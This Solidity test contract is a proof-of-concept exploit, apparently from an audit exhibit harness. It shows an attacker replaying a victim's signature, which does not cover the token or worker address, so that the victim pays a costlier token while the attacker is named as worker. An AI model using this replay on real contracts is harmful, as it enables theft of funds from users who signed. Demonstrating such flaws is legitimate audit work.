// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L02_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        address attacker = vm.addr(0xB0B);
        MockERC20 expensive = new MockERC20();

        // Admin configures two payment tokens with different costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(expensive));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setCreateAgentTokenCost(address(expensive), 1000e18);

        // Victim signs a deployment digest that does NOT cover tokenAddress/privateWorkerAddress
        bytes32 pid = keccak256("proj1");
        string memory prop = "base64Proposal";
        string memory url = "app.crestal.network";
        (bytes memory sig, address victim) = generateSignature(pid, prop, url);

        // Victim funds and approves both tokens (extra approval of expensive token)
        mockToken.mint(victim, 1000e18);
        expensive.mint(victim, 5000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        expensive.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        // Register watchers AFTER minting, BEFORE funds move
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(expensive));

        // Attacker replays victim's signature, substituting expensive token + attacker as worker
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, prop, attacker, url, address(expensive), sig);

        // Victim was forced to pay 1000e18 expensive token instead of intended 100e18 mockToken
        assertEq(expensive.balanceOf(victim), 4000e18, "victim overpaid expensive token");
        assertEq(mockToken.balanceOf(victim), 1000e18, "victim should not have paid mockToken");
    }
}
